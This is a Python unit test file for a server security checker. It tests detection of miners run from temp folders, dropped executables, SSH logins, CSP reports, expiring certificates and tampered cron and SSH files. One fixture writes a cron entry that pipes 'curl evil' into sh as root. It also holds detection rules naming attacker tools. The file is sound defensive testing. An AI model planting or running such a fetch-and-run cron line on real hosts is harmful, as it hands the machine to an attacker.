"""Unit tests for ops/security.py, the server's `hostkit-security` checks
(the rules and bookkeeping; the checks themselves run against /proc, Docker
and journald on a server).

  uv run pytest
"""
import datetime as dt
import gzip
import importlib.util
import json
import os
import shutil
import types

HERE = os.path.dirname(__file__)
spec = importlib.util.spec_from_file_location("ops_security", os.path.join(HERE, "..", "src", "hostkit", "ops", "security.py"))
sec = importlib.util.module_from_spec(spec)
spec.loader.exec_module(sec)

TEMP = ["/tmp", "/var/tmp", "/dev/shm"]


def proc(exe, argv=None, comm=None):
    return {"pid": 1, "exe": exe, "argv": argv or [exe], "comm": comm or os.path.basename(exe), "container": None}


def test_the_2026_miner_is_caught_by_its_file_not_its_name():
    # It called itself "redis-server re" while running /tmp/.kworkerd.
    why = sec.process_findings(proc("/tmp/.kworkerd (deleted)", ["redis-server", "re"], "redis-server"), TEMP)
    assert why == ["runs a program from a temporary folder"]


def test_a_script_fed_to_node_from_tmp_is_caught():
    why = sec.process_findings(proc("/usr/local/bin/node", ["node", "/tmp/.n"]), TEMP)
    assert why == ["runs a script from a temporary folder"]


def test_normal_programs_and_package_upgrades_are_not_findings():
    assert sec.process_findings(proc("/usr/local/bin/node", ["node", "server.js"]), TEMP) == []
    assert sec.process_findings(proc("/usr/lib/systemd/systemd-logind (deleted)"), TEMP) == []
    assert sec.process_findings(proc("/usr/local/bin/node", ["node", "--require", "/app/.pnp.cjs"]), TEMP) == []


def test_hidden_deleted_and_attack_tools():
    assert sec.process_findings(proc("/app/data/.x"), TEMP) == ["runs a program with a hidden name"]
    assert sec.process_findings(proc("/app/data/x (deleted)"), TEMP) == ["runs a program whose file was deleted"]
    assert sec.process_findings(proc("/bin/busybox", ["ssl_client"], "ssl_client"), TEMP) == \
        ["runs ssl_client, a tool attackers use"]


def st(mode=0o100644, size=10):
    return types.SimpleNamespace(st_mode=mode, st_size=size)


def test_dropped_files():
    assert sec.file_findings("/tmp/x", st(), b"\x7fELF") == ["a program (ELF)"]
    assert sec.file_findings("/tmp/.hi_mongo", st(0o040755), b"") == ["named like the 2026 intrusion's files"]
    assert sec.file_findings("/dev/shm/XXa8Bc9dEf", st(), b"#!/b") == \
        ["named like the 2026 intrusion's marker files (XX + random)"]
    assert sec.file_findings("/tmp/.run", st(0o100755), b"#!/b") == ["a hidden executable"]
    # What healthy containers keep there: sockets, MinIO's .mc folder, data files.
    assert sec.file_findings("/tmp/.mc", st(0o040700), b"") == []
    assert sec.file_findings("/tmp/mongodb-27017.sock", st(0o140777), b"") == []
    assert sec.file_findings("/dev/shm/PostgreSQL.1364902284", st(0o100600), b"\x00\x00") == []


def test_a_finding_is_sent_when_new_then_once_per_reminder_period():
    new, again, state = sec.due({"a": "A"}, {}, 1000, 3600)
    assert (new, again) == (["A"], [])
    new, again, state = sec.due({"a": "A"}, state, 1000 + 1800, 3600)
    assert (new, again) == ([], [])
    new, again, state = sec.due({"a": "A", "b": "B"}, state, 1000 + 3600, 3600)
    assert (new, again) == (["B"], ["A"]) and state["a"]["first"] == 1000
    _, _, state = sec.due({}, state, 9999, 3600)
    assert state == {}                     # gone: forgotten, so it would count as new again


def test_ssh_networks_and_log_lines():
    assert sec.network("129.222.149.11") == sec.network("129.222.149.197") == "129.222.149.0/24"
    assert sec.network("2001:db8::1") == "2001:db8::/64"
    m = sec.ACCEPTED.match("Accepted publickey for root from 102.22.170.151 port 26403 ssh2: RSA SHA256:abc")
    assert m.groups() == ("publickey", "root", "102.22.170.151", "RSA", "SHA256:abc")
    assert sec.FAILED.search("Invalid user admin from 1.2.3.4 port 5").group(1) == "1.2.3.4"
    assert sec.FAILED.search("Connection closed by authenticating user root 5.6.7.8 port 1 [preauth]") is None


def test_changed_login_and_start_up_files():
    before = {"/etc/passwd": "1", "/etc/cron.d/a": "2"}
    after = {"/etc/passwd": "9", "/etc/cron.d/b": "3"}
    assert sec.changes(before, after) == ["new file /etc/cron.d/b", "removed /etc/cron.d/a", "changed /etc/passwd"]


def test_only_fixable_flaws_of_the_chosen_severities():
    def match(sev, state, vid="CVE-1", pkg="curl"):
        return {"vulnerability": {"id": vid, "severity": sev, "fix": {"state": state, "versions": ["8.23.0-r0"]}},
                "artifact": {"name": pkg, "version": "8.22.0-r0"}}
    got = sec.fixable([match("High", "fixed"), match("Critical", "fixed", "CVE-2", "brotli"),
                       match("High", "not-fixed", "CVE-3"), match("Medium", "fixed", "CVE-4")], ["Critical", "High"])
    assert [g[1] for g in got] == ["CVE-2", "CVE-1"]


def test_image_owner_and_repository():
    assert sec.owner_of("ghcr.io/acme/bazaar-website:main") == "ghcr.io/acme"
    assert sec.owner_of("nginxinc/nginx-unprivileged:1.30.6-alpine@sha256:f5") == "Docker Hub (nginxinc)"
    assert sec.owner_of("postgres:18-alpine") == "Docker Hub"
    assert sec.repository("ghcr.io/x/app:main") == "ghcr.io/x/app"
    assert sec.repository("registry:5000/app@sha256:ab") == "registry:5000/app"


def test_access_logs_in_the_edge_format_any_rotation(tmp_path):
    line = ('{t} bazaar.example 8.217.145.188 "GET /.env HTTP/1.1" 403 0 rt=0.000 uct=- urt=- ua="-" us=- '
            'rid=e3 "-" "curl"\n')
    now = dt.datetime.now(dt.timezone.utc)
    recent = now.strftime("%Y-%m-%dT%H:%M:%S+00:00")
    old = (now - dt.timedelta(days=30)).strftime("%Y-%m-%dT%H:%M:%S+00:00")
    (tmp_path / "bazaar.access.log").write_text(line.format(t=recent) + line.format(t=old))
    with gzip.open(tmp_path / "pantry.access.log-20261027-1.gz", "wt") as f:
        f.write(line.format(t=recent))
    (tmp_path / "bazaar.example.access.log").write_text('1.2.3.4 - - [27/Oct/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1\n')
    got = sorted(sec.nginx_lines(str(tmp_path), now - dt.timedelta(days=7)))
    assert got == [("bazaar", "8.217.145.188", "GET /.env HTTP/1.1", 403), ("pantry", "8.217.145.188", "GET /.env HTTP/1.1", 403)]


def test_refused_outbound_connections_in_the_kernel_log():
    m = sec.EGRESS.search("hostkit-egress[enforce] IN=br-1 OUT=eth0 SRC=172.20.0.5 DST=185.177.72.3 LEN=60 "
                          "TOS=0x00 PROTO=TCP SPT=40000 DPT=20026 WINDOW=64240 SYN URGP=0")
    assert m.groups() == ("enforce", "172.20.0.5", "185.177.72.3", "TCP", "20026")


def test_the_image_email_stays_readable_with_hundreds_of_flaws():
    ref = "node:20-bookworm"
    flaws = [("Critical" if i < 3 else "High", f"CVE-{i}", "pkg", "1", "2") for i in range(15)]
    new = [{"key": f"k{i}", "app": "heavy", "ref": ref, "flaw": f} for i, f in enumerate(flaws)]
    body = sec.images_body({"REPORT_DIR": "/var/log/hostkit/security"}, {"heavy": [(ref, flaws)]}, new, False)
    assert "  heavy: node:20-bookworm (from Docker Hub): 3 / 12" in body
    assert body.count("CVE-") == 10 and "… and 5 more in node:20-bookworm" in body
    assert sec.images_subject(new, False) == "security: new image flaws that have a fix (3 Critical, 12 High)"


def test_csp_reports_are_summed_by_site_directive_and_origin(tmp_path):
    now = dt.datetime.now(dt.timezone.utc)
    def line(report, t=now):
        return json.dumps({"time": t.strftime("%Y-%m-%dT%H:%M:%S+00:00"), "host": "bazaar.example", "ip": "198.51.100.7",
                           "ua": "x", "report": json.dumps(report)}) + "\n"
    (tmp_path / "csp-reports.log").write_text(
        line({"csp-report": {"effective-directive": "connect-src", "blocked-uri": "https://api.example.com/v1?k=1"}})
        + line({"csp-report": {"violated-directive": "script-src 'self'", "blocked-uri": "eval"}})
        + line({"csp-report": {"effective-directive": "img-src", "blocked-uri": "https://old.example"}},
               now - dt.timedelta(days=30))
        + json.dumps({"time": now.strftime("%Y-%m-%dT%H:%M:%S+00:00"), "host": "bazaar.example", "ip": "1.2.3.4",
                      "ua": "x", "report": ""}) + "\n"
        + "not json\n")
    got = list(sec.csp_reports(str(tmp_path), now - dt.timedelta(days=7)))
    assert got == [("bazaar.example", "connect-src", "https://api.example.com", "198.51.100.7", False),
                   ("bazaar.example", "script-src", "eval", "198.51.100.7", False)]


def test_csp_reports_say_when_the_enforced_policy_blocked(tmp_path):
    now = dt.datetime.now(dt.timezone.utc)
    (tmp_path / "csp-reports.log").write_text(json.dumps({
        "time": now.strftime("%Y-%m-%dT%H:%M:%S+00:00"), "host": "bazaar.example", "ip": "198.51.100.7", "ua": "x",
        "args": "enforced", "report": json.dumps({"csp-report": {"effective-directive": "style-src-elem",
                                                                  "blocked-uri": "https://cdn.example/a.css"}})}) + "\n")
    got = list(sec.csp_reports(str(tmp_path), now - dt.timedelta(days=7)))
    assert got == [("bazaar.example", "style-src-elem", "https://cdn.example", "198.51.100.7", True)]


TH = {"min_requests": 10, "min_errors": 5, "error_percent": 10, "slow_ms": 2000, "min_slow": 5,
      "slow_percent": 20, "min_minutes": 30}


def burst(start, minutes, app, ip, status, secs, per_slot):
    """per_slot requests in each 10-minute slot from start, for `minutes`."""
    out = []
    for m in range(0, minutes, 10):
        t = start + dt.timedelta(minutes=m)
        out += [(t, app, ip, "GET /api/x?y=1 HTTP/1.1", status, secs)] * per_slot
    return out


def test_only_lasting_problems_from_real_visitors_are_reported():
    t0 = dt.datetime(2026, 10, 29, 8, 0, tzinfo=dt.timezone.utc)
    lines = (burst(t0, 40, "shop", "1.1.1.1", 200, 0.1, 12) + burst(t0, 40, "shop", "1.1.1.1", 502, 0.1, 6)
             # a probing address: refused at the edge, then its errors and slow requests do not count
             + [(t0, "(no site)", "6.6.6.6", "GET /.env HTTP/1.1", 444, 0.0)]
             + burst(t0, 60, "blog", "6.6.6.6", 500, 9.0, 20)
             # a 20-minute blip: under 30 minutes
             + burst(t0, 20, "wiki", "2.2.2.2", 200, 0.1, 10) + burst(t0, 20, "wiki", "2.2.2.2", 500, 0.1, 10)
             # slow for an hour, plus a long-lived WebSocket that must not count
             + burst(t0, 60, "inbox", "3.3.3.3", 200, 3.5, 10) + burst(t0, 60, "inbox", "3.3.3.3", 200, 0.1, 10)
             + burst(t0, 60, "chat", "4.4.4.4", 101, 1200.0, 30) + burst(t0, 60, "chat", "4.4.4.4", 200, 0.1, 12))
    found, ignored = sec.app_problems(lines, TH)
    assert sorted(found) == ["inbox", "shop"]
    assert ignored == 120                                        # blog's 6 slots × 20 from the probing address
    shop = found["shop"]
    assert len(shop["slots"]) == 4 and shop["errors"] == {"502 /api/x": 24}
    assert sec.periods(shop["slots"]) == ["29 08:00-08:40"]
    assert found["inbox"]["slow"] == {"/api/x": 60}


def test_certificates_expiring_within_the_warning_window_are_findings(tmp_path):
    import shutil
    import subprocess
    if not shutil.which("openssl"):
        import pytest
        pytest.skip("needs openssl")
    for name, days in (("soon", 5), ("later", 90)):
        subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", str(days), "-subj",
                        f"/CN={name}", "-keyout", str(tmp_path / f"{name}.key"), "-out", str(tmp_path / f"{name}.crt")],
                       check=True, capture_output=True)
    (tmp_path / "broken.crt").write_text("not a certificate")
    now = dt.datetime.now(dt.timezone.utc)
    found = sec.cert_findings(str(tmp_path), now, 21)
    texts = sorted(found.values())
    assert any(t.startswith("edge: soon.crt expires in 4 days") or t.startswith("edge: soon.crt expires in 5 days")
               for t in texts), texts
    assert not any("later.crt" in t for t in texts)
    assert "edge: broken.crt is not a certificate openssl can read" in texts
    assert sec.cert_findings(str(tmp_path), now + dt.timedelta(days=100), 21)["cert|later.crt|" + next(
        k.split("|")[2] for k in sec.cert_findings(str(tmp_path), now + dt.timedelta(days=100), 21) if "later" in k)
    ].startswith("edge: later.crt expired")
    assert sec.cert_findings(str(tmp_path / "absent"), now, 21) == {}


# -- hostkit's own runs and the watch (R38, R40) --------------------------------
# Cases A-D and the control are the release review's reproductions.

def run_conf(tmp_path):
    etc = tmp_path / "etc"
    (etc / "cron.d").mkdir(parents=True)
    (etc / "ssh.d").mkdir()
    ak = etc / "authorized_keys"
    ak.write_text("ssh-ed25519 AAAA admin1\n")
    (etc / "ssh.d" / "hardening.conf").write_text("PasswordAuthentication no\n")
    conf = {**sec.DEFAULTS, "STATE_DIR": str(tmp_path / "state"), "REPORT_DIR": str(tmp_path / "rep"),
            "WATCH_FILES": f"{ak} {etc / 'cron.d'} {etc / 'ssh.d'}", "RUN_MARK": str(tmp_path / "run-start")}
    st = sec.State(conf, "watch")
    st.data["learned"]["files"] = sec.file_digests(conf["WATCH_FILES"].split())
    st.save()
    return conf, etc, ak


def atomic_write(path, text):        # how Ansible's lineinfile, template and copy write
    tmp = path.parent / (".ansible_tmp" + path.name)
    tmp.write_text(text)
    os.replace(tmp, path)


def next_watch(conf):
    st = sec.State(conf, "watch")
    return sec.watched_file_events(conf, st, sec.Report(conf, "watch", True),
                                   sec.file_digests(conf["WATCH_FILES"].split()), False)


def test_a_change_made_before_the_run_is_reported_even_when_the_run_rewrites_that_file(tmp_path, capsys):
    conf, etc, ak = run_conf(tmp_path)                                         # case A
    ak.write_text(ak.read_text() + "ssh-ed25519 BBBB attacker\n")
    sec.cmd_run_start(conf, False)
    atomic_write(ak, ak.read_text() + "ssh-ed25519 CCCC admin2\n")              # the ssh role adds a key
    sec.cmd_run_end(conf, False)
    assert next_watch(conf) == [f"host: changed {ak}"]


def test_a_file_planted_before_the_run_is_reported_and_one_written_during_it_is_listed(tmp_path, capsys):
    conf, etc, ak = run_conf(tmp_path)                                         # case B
    (etc / "cron.d" / "x").write_text("* * * * * root curl evil|sh\n")
    sec.cmd_run_start(conf, False)
    (etc / "cron.d" / "x").write_text("* * * * * root curl evil|sh\n")         # rewritten during the run
    (etc / "cron.d" / "y").write_text("written by someone else during the run\n")
    sec.cmd_run_end(conf, False)
    out = capsys.readouterr().out
    assert next_watch(conf) == [f"host: new file {etc / 'cron.d' / 'x'}"]
    assert "1 watched file(s) changed during the run" in out and str(etc / "cron.d" / "y") in out


def test_a_removal_before_the_run_is_reported_whatever_the_run_writes_nearby(tmp_path):
    conf, etc, ak = run_conf(tmp_path)                                         # case C
    hardening = etc / "ssh.d" / "hardening.conf"
    hardening.unlink()
    sec.cmd_run_start(conf, False)
    atomic_write(etc / "ssh.d" / "other.conf", "X\n")
    sec.cmd_run_end(conf, False)
    assert next_watch(conf) == [f"host: removed {hardening}"]


def test_a_folder_removed_before_the_run_is_reported(tmp_path):
    conf, etc, ak = run_conf(tmp_path)                                         # case D
    shutil.rmtree(etc / "ssh.d")
    sec.cmd_run_start(conf, False)
    sec.cmd_run_end(conf, False)                                               # a deploy that never touches it
    assert next_watch(conf) == [f"host: removed {etc / 'ssh.d' / 'hardening.conf'}"]


def test_a_change_before_a_run_that_leaves_it_alone_is_reported(tmp_path):
    conf, etc, ak = run_conf(tmp_path)                                         # the control
    ak.write_text(ak.read_text() + "ssh-ed25519 BBBB attacker\n")
    sec.cmd_run_start(conf, False)
    sec.cmd_run_end(conf, False)
    assert next_watch(conf) == [f"host: changed {ak}"]


def test_the_runs_own_writes_and_removals_are_learnt(tmp_path, capsys):
    conf, etc, ak = run_conf(tmp_path)
    sec.cmd_run_start(conf, False)
    atomic_write(ak, ak.read_text() + "ssh-ed25519 CCCC admin2\n")
    (etc / "ssh.d" / "hardening.conf").unlink()
    (etc / "cron.d" / "hostkit-backup").write_text("unit\n")
    sec.cmd_run_end(conf, False)
    assert next_watch(conf) == []
    assert not os.path.exists(conf["RUN_MARK"])
    assert "3 watched file(s) changed during the run" in capsys.readouterr().out


def test_the_watch_waits_for_a_run_in_progress_but_not_for_a_stale_or_old_style_mark(tmp_path):
    import json, time
    conf, etc, ak = run_conf(tmp_path)
    ak.write_text("changed\n")
    sec.cmd_run_start(conf, False)
    assert next_watch(conf) == []                                              # left for after the run
    mark = json.load(open(conf["RUN_MARK"]))
    mark["start"] -= int(conf["RUN_MARK_HOURS"]) * 3600 + 1                     # a run that stopped early
    json.dump(mark, open(conf["RUN_MARK"], "w"))
    assert next_watch(conf) == [f"host: changed {ak}"]
    open(conf["RUN_MARK"], "w").write(f"{int(time.time())}\n")                 # 0.3.1 candidate's mark
    assert sec.run_mark(conf) is None


def test_run_end_without_a_mark_learns_nothing(tmp_path, capsys):
    conf, etc, ak = run_conf(tmp_path)
    ak.write_text("changed\n")
    sec.cmd_run_end(conf, False)
    assert "no run in progress" in capsys.readouterr().out
    assert next_watch(conf) == [f"host: changed {ak}"]


def test_a_change_the_run_put_back_is_still_reported(tmp_path, capsys):
    conf, etc, ak = run_conf(tmp_path)                                         # case I
    hardening = etc / "ssh.d" / "hardening.conf"
    learnt = hardening.read_text()
    hardening.write_text("PasswordAuthentication yes\n")                       # before the run
    (etc / "cron.d" / "gone").write_text("x\n")                                 # added, then removed by the run
    sec.cmd_run_start(conf, False)
    atomic_write(hardening, learnt)                                             # the ssh role restores it
    (etc / "cron.d" / "gone").unlink()
    sec.cmd_run_end(conf, False)
    out = capsys.readouterr().out
    assert "2 watched file(s) differed when the run started and the run put them back" in out
    events = next_watch(conf)
    assert sorted(events) == sorted([f"host: changed {hardening} before a hostkit run, which put it back as learnt",
                                     f"host: new file {etc / 'cron.d' / 'gone'} before a hostkit run, which put it back as learnt"])
    st = sec.State(conf, "watch")                                               # a watch that saves: once only
    sec.watched_file_events(conf, st, sec.Report(conf, "watch", True), sec.file_digests(conf["WATCH_FILES"].split()), False)
    st.save()
    assert next_watch(conf) == []
